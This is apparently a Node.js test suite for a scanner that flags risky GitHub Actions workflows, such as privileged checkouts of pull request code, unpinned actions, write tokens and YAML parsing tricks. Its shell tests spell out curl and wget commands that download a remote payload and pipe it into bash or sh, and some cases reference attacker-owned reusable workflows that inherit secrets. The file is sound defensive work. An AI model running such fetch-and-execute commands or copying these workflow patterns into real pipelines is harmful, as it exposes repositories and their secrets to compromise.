'use strict';
const test=require('node:test'),assert=require('node:assert/strict');
const {inspectWorkflow}=require('./ultra_sentinel_yaml_ast.cjs');
const SHA='a'.repeat(40);
const ref='${{ github.head_ref }}';
const prNumber='${{ github.event.pull_request.number }}';
const checkout=(action='actions/checkout@'+SHA,refValue=ref)=>
 'permissions: read-all\njobs:\n  audit:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: '+action+'\n        with:\n          ref: '+refValue+'\n';
const safeAction='jobs:\n  audit:\n    steps:\n      - uses: actions/checkout@'+SHA+'\n        with:\n          ref: main\n';
const run=(cmd)=>'on: push\njobs:\n  audit:\n    steps:\n      - run: '+cmd+'\n';
const cases=[];
const add=(title,src,status,rule)=>cases.push({title,src,status,rule});
for(const [name,trigger] of [
 ['plain','on: pull_request_target\n'],
 ['double-quoted','"on": "pull_request_target"\n'],
 ['single-quoted',"'on': 'pull_request_target'\n"],
 ['unicode-key','"\\u006fn": pull_request_target\n'],
 ['flow-trigger','on: {pull_request_target: {types: [opened]}}\n'],
 ['flow-list','on: [push, pull_request_target]\n'],
 ['block-list','on:\n  - push\n  - pull_request_target\n'],
 ['anchored','on: &trigger pull_request_target\n'],
 ['aliased','trigger: &safeEvent pull_request_target\non: *safeEvent\n'],
 ['folded','on: >-\n  pull_request_target\n'],
 ['indent-indicator','on: >2-\n  pull_request_target\n'],
 ['indented-root','  on: pull_request_target\n']
])add('privileged event '+name,
 name==='indented-root'?'  on: pull_request_target\n'+checkout().split('\n').map(row=>row?'  '+row:row).join('\n'):trigger+checkout(),
 'REVIEW_REQUIRED','PRIVILEGED_PR_CODE_CHECKOUT');
for(const [name,trigger] of [
 ['push','on: push\n'], ['pull-request','on: pull_request\n'],
 ['workflow-dispatch','on: workflow_dispatch\n'], ['issues','on: issues\n'],
 ['release','on: release\n'], ['schedule','on: schedule\n'],
 ['flow-push','on: [push, workflow_dispatch]\n'],
 ['map-push','on: {push: {branches: [main]}}\n'],
 ['quoted-push','"on": "push"\n'],
 ['indented-push','  on: push\n']
])add((['workflow-dispatch','issues','release','flow-push'].includes(name)?
 'privileged event ':'benign event ')+name,trigger+checkout(),'REVIEW_REQUIRED',
 ['workflow-dispatch','issues','release','flow-push'].includes(name)?
  'PRIVILEGED_PR_CODE_CHECKOUT':'PRIVILEGED_PR_CODE_CHECKOUT_NEGATIVE');
for(const [name,action,refValue] of [
 ['unpinned tag','actions/checkout@v6','main'],
 ['unpinned version','actions/setup-node@v4','main'],
 ['unpinned branch','actions/checkout@main','main'],
 ['unpinned semver','vendor/action@1.2.3','main'],
 ['pr head', 'actions/checkout@'+SHA,'${{ github.head_ref }}'],
 ['pr head sha','actions/checkout@'+SHA,'${{ github.event.pull_request.head.sha }}'],
 ['pr merge numeric','actions/checkout@'+SHA,'refs/pull/123/merge'],
 ['pr head numeric','actions/checkout@'+SHA,'refs/pull/123/head'],
 ['pr merge dynamic','actions/checkout@'+SHA,'refs/pull/'+prNumber+'/merge'],
 ['pr format dynamic','actions/checkout@'+SHA,'${{ format("refs/pull/{0}/merge", github.event.pull_request.number) }}'],
 ['quoted checkout','"actions/checkout@'+SHA+'"','${{ github.head_ref }}'],
 ['anchored checkout','&chosen actions/checkout@'+SHA,'${{ github.head_ref }}']
])add('action attack '+name,'on: pull_request_target\n'+checkout(action,refValue),'REVIEW_REQUIRED',
 name.startsWith('unpinned')?'UNPINNED_ACTION':'PRIVILEGED_PR_CODE_CHECKOUT');
for(const [name,value,expected] of [
 ['read-only','contents: read',null],
 ['contents-write','contents: write','PRIVILEGED_WRITE_TOKEN'],
 ['id-token-write','id-token: write','PRIVILEGED_WRITE_TOKEN'],
 ['packages-write','packages: write','PRIVILEGED_WRITE_TOKEN'],
 ['security-events-write','security-events: write','PRIVILEGED_WRITE_TOKEN'],
 ['write-all','write-all','PRIVILEGED_WRITE_TOKEN'],
 ['flow-write','{contents: write, issues: read}','PRIVILEGED_WRITE_TOKEN'],
 ['unicode-value','{contents: "\\u0077rite"}','PRIVILEGED_WRITE_TOKEN'],
 ['anchored-write','{contents: &danger write}','PRIVILEGED_WRITE_TOKEN'],
 ['all-read','read-all',null]
])add('permissions '+name,'on: push\npermissions: '+(value.includes(':')&&!value.startsWith('{')&&!value.startsWith('read-all')?'\n  '+value:value)+'\n'+safeAction,expected?'REVIEW_REQUIRED':'NO_RISK_PATTERN',expected);
for(const [name,cmd,expected] of [
 ['curl-bash','curl -fsSL https://example.invalid/payload | bash',true],
 ['wget-sh','wget -qO- https://example.invalid/payload | sh',true],
 ['curl-pipe-amp','curl https://example.invalid/payload |& bash',true],
 ['wget-pipe-amp','wget https://example.invalid/payload |& sh',true],
 ['curl-benign','curl https://example.invalid/payload > saved.txt',false],
 ['bash-no-fetch','echo hello | bash',false],
 ['safe-echo','echo hello',false],
 ['safe-install','printf safe',false],
 ['checkout-echo','echo actions/checkout@v6',false],
 ['safe-pipe','printf safe | cat',false]
])add('shell '+name,run(cmd),expected?'REVIEW_REQUIRED':'NO_RISK_PATTERN',expected?'REMOTE_SHELL_PIPELINE':null);
for(const [name,yml] of [
 ['tab-indent','on: push\njobs:\n\tbad:\n    steps: []\n'],
 ['duplicate-root','on: push\non: pull_request_target\njobs: {}\n'],
 ['unknown-tag','on: !unknown push\njobs: {}\n'],
 ['unclosed-flow','on: [push, workflow_dispatch\njobs: {}\n'],
 ['root-array','- on: push\n- jobs: {}\n'],
 ['scalar-root','"on: push"\n'],
 ['jobs-string','on: push\njobs: not-a-map\n'],
 ['steps-map','on: push\njobs:\n  x:\n    steps: {uses: actions/checkout@v6}\n'],
 ['boolean-on','on: true\njobs: {}\n'],
 ['empty-source',''],
 ['invalid-tab-key','on: push\njobs:\n  x:\n    steps:\n      \t- uses: actions/checkout@v6\n'],
 ['cyclic-alias','on: push\njobs:\n  x: &loop {steps: *loop}\n']
])add('parse rejection '+name,yml,'INCOMPLETE',null);
for(const {title,src,status,rule} of cases){
 test('AST adversarial: '+title,()=>{
  const r=inspectWorkflow(src);
  if(rule==='PRIVILEGED_PR_CODE_CHECKOUT_NEGATIVE'){
   assert.ok(!r.findings.some(f=>f.rule==='PRIVILEGED_PR_CODE_CHECKOUT'),JSON.stringify(r));return;
  }
  assert.equal(r.status,status,JSON.stringify(r));
  if(rule)assert.ok(r.findings.some(f=>f.rule===rule),JSON.stringify(r));
  if(status==='INCOMPLETE')assert.equal(r.coverage.partial,true);
 });
}
test('AST matrix guarantees at least 50 independent YAML traps',()=>{
 assert.ok(cases.length>=50,String(cases.length));
});

test('AST bootstrap wiring: parse existing trusted Sentinel workflows without source execution',()=>{
 const fs=require('node:fs'),path=require('node:path');
 for(const filename of [
  'ultra-sentinel-auto-review.yml',
  'ultra-sentinel-core-check.yml',
  'ultra-sentinel-independent-review.yml',
  'ultra-sentinel-self-review.yml',
  'ultra-sentinel-mutation.yml'
 ]){
  const full=path.resolve(__dirname,'../workflows',filename);
  const content=fs.readFileSync(full,'utf8');
  const verdict=inspectWorkflow(content,{path:'.github/workflows/'+filename});
  assert.notEqual(verdict.status,'INCOMPLETE',
   filename+': '+JSON.stringify(verdict));
 }
});
test('AST safety: BOM at root is recognized without skipping privileged trigger',()=>{
 const content='\ufeffon: pull_request_target\njobs:\n  audit:\n    steps:\n'+
  '      - uses: actions/checkout@'+SHA+
  '\n        with:\n          ref: ${{ github.head_ref }}';
 const verdict=inspectWorkflow(content);
 assert.ok(verdict.findings.some(f=>f.rule==='PRIVILEGED_PR_CODE_CHECKOUT'),
  JSON.stringify(verdict));
});

test('AST merge <<: *alias inherits dangerous checkout and ref instead of masking it',()=>{
 const yaml=['on: pull_request_target',
 'shared: &checkout {uses: "actions/checkout@'+SHA+'", with: {ref: "${{ github.head_ref }}"}}',
 'jobs:','  audit:','    steps:','      - <<: *checkout'].join('\n');
 const r=inspectWorkflow(yaml);
 assert.ok(r.findings.some(f=>f.rule==='PRIVILEGED_PR_CODE_CHECKOUT'),JSON.stringify(r));
});
test('AST merge <<: *alias inherits writable permissions and never claims safe',()=>{
 const yaml=['on: push', 'base: &writer {contents: write}',
 'permissions:', '  <<: *writer', 'jobs:','  test:','    steps:','      - run: echo safe'].join('\n');
 const r=inspectWorkflow(yaml);
 assert.ok(r.findings.some(f=>f.rule==='PRIVILEGED_WRITE_TOKEN')||r.coverage.partial,
 JSON.stringify(r));
});
test('AST step alias resolves concrete checkout rather than skipping steps',()=>{
 const yaml=['on: pull_request_target','jobs:','  test:','    steps:',
 '      - &source {uses: "actions/checkout@'+SHA+'", with: {ref: "${{ github.head_ref }}"}}',
 '      - *source'].join('\n');
 const r=inspectWorkflow(yaml);
 assert.ok(r.findings.some(f=>f.rule==='PRIVILEGED_PR_CODE_CHECKOUT'),JSON.stringify(r));
});
test('AST unknown tag is incomplete and cannot be executed',()=>{
 const yaml='on: push\njobs:\n  demo:\n    steps:\n      - uses: !javascript/object actions/checkout@v6\n';
 const r=inspectWorkflow(yaml);
 assert.equal(r.status,'INCOMPLETE');
});
test('AST excessively large untrusted YAML fails closed',()=>{
 const src='on: push\njobs: {}\n#'+('x'.repeat(160001));
 const r=inspectWorkflow(src);
 assert.equal(r.status,'INCOMPLETE');
 assert.equal(r.coverage.partial,true);
});
test('AST numeric ref in checkout is not silently treated as a trusted branch',()=>{
 const y='on: pull_request_target\njobs:\n  t:\n    steps:\n      - uses: actions/checkout@'+SHA+
 '\n        with:\n          ref: 100\n';
 const r=inspectWorkflow(y);
 assert.equal(r.status,'INCOMPLETE',JSON.stringify(r));
});
test('AST missing on trigger does not claim a healthy workflow',()=>{
 const r=inspectWorkflow('jobs:\n  t:\n    steps:\n      - run: echo hi\n');
 assert.equal(r.status,'INCOMPLETE',JSON.stringify(r));
});

test('Codex P1 AST: privileged checkout from dynamic fork repository must BLOCK',()=>{
 const y=['on: pull_request_target','jobs:','  audit:','    steps:',
 '      - uses: actions/checkout@'+SHA,
 '        with:',
 '          repository: ${{ github.event.pull_request.head.repo.full_name }}',
 '          ref: main'].join('\n');
 const r=inspectWorkflow(y);
 assert.ok(r.findings.some(f=>f.rule==='PRIVILEGED_PR_CODE_CHECKOUT'&&f.severity==='BLOCKER'),JSON.stringify(r));
});
test('Codex P1 AST: dynamic fork repository with fixed commit must still BLOCK',()=>{
 const y=['on: pull_request_target','jobs:','  audit:','    steps:',
 '      - uses: actions/checkout@'+SHA,
 '        with:',
 '          repository: ${{ github.event.pull_request.head.repo.full_name }}',
 '          ref: '+SHA].join('\n');
 const r=inspectWorkflow(y);
 assert.ok(r.findings.some(f=>f.rule==='PRIVILEGED_PR_CODE_CHECKOUT'),JSON.stringify(r));
});
test('Codex P1 AST: normal literal repository and main ref remain safe',()=>{
 const y=['on: pull_request_target','permissions: read-all','jobs:','  audit:','    runs-on: ubuntu-latest','    steps:',
 '      - uses: actions/checkout@'+SHA,
 '        with:', '          repository: cardenaspiero255-lang/gamehub-ultra',
 '          ref: main'].join('\n');
 const r=inspectWorkflow(y,{trustedRepository:'cardenaspiero255-lang/gamehub-ultra'});
 assert.ok(!r.findings.some(f=>f.rule==='PRIVILEGED_PR_CODE_CHECKOUT'),JSON.stringify(r));
 assert.equal(r.coverage.partial,false,JSON.stringify(r));
});
test('Codex P1 AST: reusable workflow from mutable third party branch is HIGH',()=>{
 const y=['on: push','jobs:', '  external:',
 '    uses: attacker/repo/.github/workflows/build.yml@main',
 '    secrets: inherit'].join('\n');
 const r=inspectWorkflow(y);
 assert.ok(r.findings.some(f=>f.rule==='UNPINNED_REUSABLE_WORKFLOW'),JSON.stringify(r));
});
test('Codex P1 AST: reusable workflow from semver tag is HIGH',()=>{
 const y=['on: push','jobs:', '  external:',
 '    uses: vendor/repo/.github/workflows/build.yaml@v1'].join('\n');
 const r=inspectWorkflow(y);
 assert.ok(r.findings.some(f=>f.rule==='UNPINNED_REUSABLE_WORKFLOW'),JSON.stringify(r));
});
test('Codex P1 AST: external workflow pinned by 40-char SHA is accepted',()=>{
 const y=['on: push','jobs:', '  external:',
 '    uses: vendor/repo/.github/workflows/build.yml@'+SHA].join('\n');
 const r=inspectWorkflow(y);
 assert.equal(r.status,'NO_RISK_PATTERN',JSON.stringify(r));
 assert.equal(r.coverage.partial,false);
});
test('Local reusable workflow does not need remote SHA but callee is unverified',()=>{
 const y=['on: push','jobs:', '  local:',
 '    uses: ./.github/workflows/build.yml'].join('\n');
 const r=inspectWorkflow(y);
 assert.equal(r.status,'INCOMPLETE',JSON.stringify(r));
 assert.ok(!r.findings.some(f=>f.rule==='UNPINNED_REUSABLE_WORKFLOW'),JSON.stringify(r));
});
test('Codex P1 AST: non-string job uses fails closed',()=>{
 const y=['on: push','jobs:', '  external:',
 '    uses: {what: unsafe}'].join('\n');
 const r=inspectWorkflow(y);
 assert.equal(r.status,'INCOMPLETE',JSON.stringify(r));
});
test('P2: independent review must preserve AST attestation to final report',()=>{
 const fs=require('node:fs'),path=require('node:path');
 const source=fs.readFileSync(path.resolve(__dirname,'../workflows/ultra-sentinel-independent-review.yml'),'utf8');
 assert.ok(source.includes('let protectedChanges=null,structural=null;'));
 assert.ok(!source.includes('const structural=reviewWorkflowSources'), 'inner structural shadows report evidence');
 assert.ok(!source.includes('const protectedChanges=evaluateProtectedChanges'), 'inner protectedChanges shadows report evidence');
 assert.ok(source.includes('report.structuralYaml=structural;'));
 assert.ok(source.includes('report.protectedChanges=protectedChanges;'));
});

test('proactive: unpinned reusable workflow is BLOCKER, not advisory-only',()=>{
 const y=['on: push','jobs:','  exposed:',
 '    uses: malicious/repo/.github/workflows/run.yml@main',
 '    secrets: inherit'].join('\n');
 const r=inspectWorkflow(y);
 assert.ok(r.findings.some(f=>f.rule==='UNPINNED_REUSABLE_WORKFLOW'&&f.severity==='BLOCKER'),JSON.stringify(r));
});
test('proactive: dynamic reusable workflow expression must never be treated as pinned',()=>{
 const y=['on: pull_request_target','jobs:','  exposed:',
 '    uses: ${{ inputs.workflow }}'].join('\n');
 const r=inspectWorkflow(y);
 assert.ok(r.findings.some(f=>f.rule==='UNPINNED_REUSABLE_WORKFLOW'&&f.severity==='BLOCKER'),JSON.stringify(r));
});
test('proactive: privileged checkout with unresolved repository input fails closed',()=>{
 const y=['on: pull_request_target','jobs:','  t:','    steps:',
 '      - uses: actions/checkout@'+SHA,'        with:',
 '          repository: ${{ inputs.repository }}', '          ref: main'].join('\n');
 const r=inspectWorkflow(y);
 assert.equal(r.status,'INCOMPLETE',JSON.stringify(r));
 assert.equal(r.coverage.partial,true);
});
test('proactive: privileged checkout with unresolved ref input fails closed',()=>{
 const y=['on: pull_request_target','jobs:','  t:','    steps:',
 '      - uses: actions/checkout@'+SHA,'        with:',
 '          repository: owner/trusted', '          ref: ${{ inputs.ref }}'].join('\n');
 const r=inspectWorkflow(y);
 assert.equal(r.status,'INCOMPLETE',JSON.stringify(r));
});
test('proactive: privileged checkout of same repository and github.sha is accepted',()=>{
 const y=['on: pull_request_target','permissions: read-all','jobs:','  t:','    steps:',
 '      - uses: actions/checkout@'+SHA,'        with:',
 '          repository: ${{ github.repository }}', '          ref: ${{ github.sha }}'].join('\n');
 const r=inspectWorkflow(y);
 assert.equal(r.status,'NO_RISK_PATTERN',JSON.stringify(r));
});
test('proactive: a job containing both uses and steps cannot be certified',()=>{
 const y=['on: push','jobs:','  t:',
 '    uses: vendor/repo/.github/workflows/run.yml@'+SHA,
 '    steps:', '      - run: echo harmless'].join('\n');
 const r=inspectWorkflow(y);
 assert.equal(r.status,'INCOMPLETE',JSON.stringify(r));
});
test('proactive: empty jobs mapping does not certify executable workflow',()=>{
 const r=inspectWorkflow('on: pull_request_target\njobs: {}\n');
 assert.equal(r.status,'INCOMPLETE',JSON.stringify(r));
});
test('proactive: step lacking run and uses is invalid evidence',()=>{
 const y=['on: push','jobs:','  t:','    steps:',
 '      - name: I do not have a command'].join('\n');
 const r=inspectWorkflow(y);
 assert.equal(r.status,'INCOMPLETE',JSON.stringify(r));
});

// Codex follow-up P1: default-branch events can carry privileged tokens and
// still inspect attacker-controlled PR refs when checking out a PR head.
test('Codex P1: issue and review comment events cannot checkout PR head silently',()=>{
 for(const trigger of [
  'issue_comment',
  'pull_request_review',
  'pull_request_review_comment',
  'discussion_comment'
 ]){
  for(const on of [`on: ${trigger}`,`on: [push, ${trigger}]`,`on: {${trigger}: {types: [created]}}`]){
   const y=[on,'jobs:','  audit:','    steps:',
    '      - uses: actions/checkout@'+SHA,
    '        with:',
    '          ref: refs/pull/${{ github.event.issue.number }}/head'
   ].join('\n');
   const result=inspectWorkflow(y);
   assert.ok(result.findings.some(x=>x.rule==='PRIVILEGED_PR_CODE_CHECKOUT'&&x.severity==='BLOCKER'),
    JSON.stringify({on,result}));
  }
 }
});

test('ROOT security: trusted independent review cannot pass green without AST deployed',()=>{
 const fs=require('node:fs'),path=require('node:path');
 const workflow=fs.readFileSync(path.resolve(__dirname,'../workflows/ultra-sentinel-independent-review.yml'),'utf8');
 assert.match(workflow,/core\.setFailed\(['"]Trusted main structural parser not deployed/);
});

// TDD RED: incomplete reasons must be attributable to a bounded error family.
test('structural AST explains inherited Bash-function and symbolic-arithmetic uncertainty',()=>{
 const src=['on: push','jobs:','  build:','    runs-on: ubuntu-latest','    steps:',
  '      - run: |','          helper() { echo safe; }',
  '          retries=2','          echo $((retries + 1))'].join('\n');
 const result=inspectWorkflow(src);
 assert.equal(result.status,'INCOMPLETE');
 assert.ok(result.coverage.reasons.includes('SHELL_FUNCTION'),JSON.stringify(result));
 assert.ok(result.coverage.reasons.includes('OPAQUE_ARITHMETIC'),JSON.stringify(result));
});
test('structural AST explains sensitive job env without leaking source values',()=>{
 const src=['on: push','jobs:','  build:','    runs-on: ubuntu-latest',
  '    env:','      DEPLOY_AUTH: '+ '$'+'{{ secrets.PRIVATE_TOKEN }}','    steps:',
  '      - uses: actions/checkout@'+SHA].join('\n');
 const result=inspectWorkflow(src);
 assert.equal(result.status,'INCOMPLETE');
 assert.ok(result.coverage.reasons.includes('SENSITIVE_ACTION_ENV'),JSON.stringify(result));
 assert.ok(!JSON.stringify(result).includes('PRIVATE_TOKEN'),JSON.stringify(result));
});
test('structural AST keeps per-workflow reasons in trusted aggregate',()=>{
 const {reviewWorkflowSources}=require('./ultra_sentinel_yaml_ast.cjs');
 const path='.github/workflows/test.yml';
 const source=['on: push','jobs:','  test:','    steps:',
  '      - run: echo $((counter + 1))'].join('\n');
 const r=reviewWorkflowSources({expected:[path],sources:{[path]:source}});
 assert.equal(r.status,'INCOMPLETE');
 assert.deepEqual(r.results[0].reasons,['OPAQUE_ARITHMETIC']);
});
test('structural AST does not invent uncertainty for supported safe workflow',()=>{
 const source=['on: push','jobs:','  build:','    runs-on: ubuntu-latest','    steps:',
  '      - run: echo safe'].join('\n');
 const result=inspectWorkflow(source);
 assert.equal(result.status,'NO_RISK_PATTERN',JSON.stringify(result));
 assert.deepEqual(result.coverage.reasons,[]);
});


test('trusted aggregate fails closed on malformed expected lists with a bounded family code',()=>{
 const {reviewWorkflowSources}=require('./ultra_sentinel_yaml_ast.cjs');
 for(const expected of [null,0,{},'not-a-workflow-list',Array(26).fill('.github/workflows/a.yml')]){
  const result=reviewWorkflowSources({expected,sources:{}});
  assert.equal(result.status,'INCOMPLETE');
  assert.ok(result.coverage.partial);
  assert.ok(result.coverage.reasons.includes('INVALID_EXPECTED_LIST'));
 }
});
test('trusted aggregate fails closed on missing, malformed and invalid workflow sources',()=>{
 const {reviewWorkflowSources}=require('./ultra_sentinel_yaml_ast.cjs');
 const good='.github/workflows/known.yml';
 for(const sources of [null,2,{},[]]){
  const result=reviewWorkflowSources({expected:[good],sources});
  assert.equal(result.status,'INCOMPLETE');
  assert.ok(result.coverage.partial);
  assert.equal(result.coverage.scanned,0);
  assert.ok(result.coverage.reasons.some(x=>x==='INVALID_WORKFLOW_SOURCES'||x==='MISSING_WORKFLOW_SOURCE'));
 }
 const invalid=reviewWorkflowSources({expected:['../untrusted.yml'],sources:{}});
 assert.equal(invalid.status,'INCOMPLETE');
 assert.ok(invalid.coverage.reasons.includes('INVALID_WORKFLOW_PATH'));
});
test('trusted aggregate preserves all attested workflow results while flagging a missing source',()=>{
 const {reviewWorkflowSources}=require('./ultra_sentinel_yaml_ast.cjs');
 const good='.github/workflows/known.yml',missing='.github/workflows/missing.yml';
 const result=reviewWorkflowSources({expected:[good,missing],sources:{
  [good]:['on: push','jobs:','  test:','    runs-on: ubuntu-latest','    steps:','      - run: echo safe'].join('\n')
 }});
 assert.equal(result.status,'INCOMPLETE');
 assert.equal(result.coverage.scanned,1);
 assert.equal(result.results[0].status,'NO_RISK_PATTERN');
 assert.ok(result.coverage.reasons.includes('MISSING_WORKFLOW_SOURCE'));
});


test('CAR-58 workflows are structurally complete under the trusted read-only YAML review',()=>{
 const fs=require('node:fs'),path=require('node:path');
 const {reviewWorkflowSources}=require('./ultra_sentinel_yaml_ast.cjs');
 const expected=[
  '.github/workflows/android.yml',
  '.github/workflows/coverage.yml',
  '.github/workflows/supabase-edge-tests.yml',
 ];
 const sources=Object.fromEntries(expected.map(file=>[
  file,fs.readFileSync(path.resolve(__dirname,'..',file.replace('.github/','')), 'utf8')
 ]));
 const result=reviewWorkflowSources({expected,sources,trustedRepository:'cardenaspiero255-lang/gamehub-ultra'});
 assert.equal(result.status,'NO_RISK_PATTERN',JSON.stringify(result));
 assert.equal(result.coverage.partial,false,JSON.stringify(result));
});
